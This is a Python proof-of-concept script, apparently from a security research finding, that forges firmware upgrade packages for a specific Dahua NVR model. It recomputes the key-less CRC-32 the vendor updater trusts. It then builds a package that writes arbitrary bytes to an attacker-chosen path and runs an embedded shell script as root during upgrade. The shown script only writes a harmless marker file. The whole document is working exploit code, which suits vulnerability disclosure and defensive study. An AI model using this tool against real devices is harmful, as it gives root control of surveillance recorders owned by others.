#!/usr/bin/env python3
"""Forge a Dahua "DHI7" upgrade package for DH-NVR6XX-4KS2 V3.210.0000.0 that the vendor
updater (TCP/3800 `upgraded`, Web `Challenge`, local `update`) accepts.

The only integrity value in the container is a key-less CRC-32 at header offset 0x2A4.
It is NOT zlib.crc32(): the vendor code (upgraded 0x40f100-0x40f13b, Challenge 0x15de1cc)
runs the standard reflected table loop over payload [0x3BC, total_size) starting from
crc = 0 and without the final XOR.  That value equals
    zlib.crc32(payload) XOR zlib.crc32(<len(payload) zero bytes>)
(checked below against the vendor package: header 0x5590D2C4 is reproduced).

usage:
  forge.py check <original.bin>                       print the CRC of the vendor package
  forge.py make  <original.bin> <out.bin> [--stale-crc] [--mark "text"]
                                                      PoC package (see build_poc)
"""
import argparse
import struct
import sys
import zlib
from pathlib import Path

PAYLOAD_OFF = 0x3BC
ITEM_STRIDE = 0x128


def zeros_crc(n, chunk=1 << 22):
    crc = 0
    block = bytes(chunk)
    while n:
        k = min(n, chunk)
        crc = zlib.crc32(block[:k], crc)
        n -= k
    return crc & 0xFFFFFFFF


def vendor_crc(data):
    """CRC-32 as computed by the vendor updater: table loop, init 0, no final XOR."""
    return (zlib.crc32(data) ^ zeros_crc(len(data))) & 0xFFFFFFFF


def parse(fw):
    h = {"version": fw[4:0x14].split(b"\0")[0].decode(), "vendor": fw[0x24:0x34].split(b"\0")[0].decode(),
         "machine": fw[0x34:0x44].split(b"\0")[0].decode(),
         "crc": struct.unpack_from("<I", fw, 0x2A4)[0], "total": struct.unpack_from("<I", fw, 0x2A8)[0],
         "need_script": struct.unpack_from("<I", fw, 0x2AC)[0]}
    items = []
    for i in range(2):
        b = 0x54 + i * ITEM_STRIDE
        off, size = struct.unpack_from("<II", fw, b + 0x20)
        items.append({"type": fw[b + 0x10:b + 0x20].split(b"\0")[0].decode(), "offset": off, "size": size,
                      "path": fw[b + 0x28:b + 0x128].split(b"\0")[0].decode()})
    h["items"] = items
    h["script_off"], h["script_size"] = struct.unpack_from("<II", fw, 0x2B0)
    h["script_path"] = fw[0x2B8:0x2D0].split(b"\0")[0].decode()
    return h


def build(fw, items, script, crc_value=None):
    """Keep the vendor header (magic, version, vendor, machine, blobs) and replace the items
    and the trailing extended script.  items = [(type, path, data), ...] (2 entries)."""
    head = bytearray(fw[:PAYLOAD_OFF])
    payload = b""
    for i, (typ, path, data) in enumerate(items):
        b = 0x54 + i * ITEM_STRIDE
        head[b + 0x10:b + 0x20] = typ.encode().ljust(0x10, b"\0")
        struct.pack_into("<II", head, b + 0x20, PAYLOAD_OFF + len(payload), len(data))
        head[b + 0x28:b + 0x128] = path.encode().ljust(0x100, b"\0")
        payload += data
    struct.pack_into("<III", head, 0x2AC, 1, PAYLOAD_OFF + len(payload), len(script))
    head[0x2B8:0x2D0] = b"/tmp/extended_script.sh".ljust(0x18, b"\0")
    blob = bytearray(head + payload + script)
    struct.pack_into("<I", blob, 0x2A8, len(blob))
    crc = vendor_crc(bytes(blob[PAYLOAD_OFF:])) if crc_value is None else crc_value
    struct.pack_into("<I", blob, 0x2A4, crc)
    return bytes(blob)


POC_SCRIPT = b"""#!/bin/sh
# B02-26 PoC: attacker-supplied pre-upgrade script, run by upgraded (root) before the flash
echo "B02-26 POC: package script executed as uid=$(id -u) euid=$(id -u) argv0=$0" > /tmp/pwned
echo "B02-26 POC: package script executed as uid=$(id -u)" > /dev/console
echo "UpgradeSupport=1"
exit 0
"""


def build_poc(fw, mark):
    """PoC package, built from the vendor header:
         item[0] type "kernel"  -> /mnt/dom_bin/bzImage   (vendor kernel bytes, unchanged)
         item[1] type "bin"     -> /tmp/poc_item_write    (attacker bytes, attacker-chosen path;
                                   types bin/rootfs/dom_bin/dom_data/bios take item.path unchecked)
         trailing script        -> /tmp/extended_script.sh (attacker script, run as root)
    "kernel" items themselves are restricted to two fixed paths (whitelist at upgraded
    0x40dfbb / 0x40e009) - a first attempt with type=kernel and a custom path was refused with
    "unknow path" (see README, Verification notes)."""
    it = parse(fw)["items"]
    kernel = fw[it[0]["offset"]:it[0]["offset"] + it[0]["size"]]
    items = [("kernel", it[0]["path"], kernel),
             ("bin", "/tmp/poc_item_write", (mark + "\n").encode())]
    return build(fw, items, POC_SCRIPT)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("cmd", choices=["check", "make"])
    ap.add_argument("fw")
    ap.add_argument("out", nargs="?")
    ap.add_argument("--stale-crc", action="store_true", help="leave the vendor CRC (negative control)")
    ap.add_argument("--mark", default="B02-26 POC arbitrary file write via item.path (type=bin)")
    a = ap.parse_args()
    fw = Path(a.fw).read_bytes()
    h = parse(fw)
    if a.cmd == "check":
        c = vendor_crc(fw[PAYLOAD_OFF:h["total"]])
        z = zlib.crc32(fw[PAYLOAD_OFF:h["total"]]) & 0xffffffff
        print(f"header CRC field      : 0x{h['crc']:08x}")
        print(f"vendor loop (recomputed) over [0x3BC,{h['total']}): 0x{c:08x}  match={c == h['crc']}")
        print(f"zlib.crc32 of same range (standard CRC-32)         : 0x{z:08x}  match={z == h['crc']}")
        for i, it in enumerate(h["items"]):
            print(f"item[{i}] type={it['type']} offset={it['offset']:#x} size={it['size']} path={it['path']}")
        print(f"need_check_script={h['need_script']} script@{h['script_off']:#x}+{h['script_size']} -> {h['script_path']}")
        return
    blob = build_poc(fw, a.mark)
    if a.stale_crc:
        blob = blob[:0x2A4] + struct.pack("<I", h["crc"]) + blob[0x2A8:]   # vendor value, no longer valid
    Path(a.out).write_bytes(blob)
    Path(a.out).write_bytes(blob)
    hh = parse(blob)
    print(f"wrote {a.out}: {len(blob)} bytes, CRC field 0x{hh['crc']:08x}, recomputed 0x{vendor_crc(blob[PAYLOAD_OFF:]):08x}, "
          f"stale={'YES (negative control)' if a.stale_crc else 'no'}")
    for i, it in enumerate(hh["items"]):
        print(f"  item[{i}] type={it['type']} offset={it['offset']:#x} size={it['size']} path={it['path']}")


if __name__ == "__main__":
    sys.exit(main())
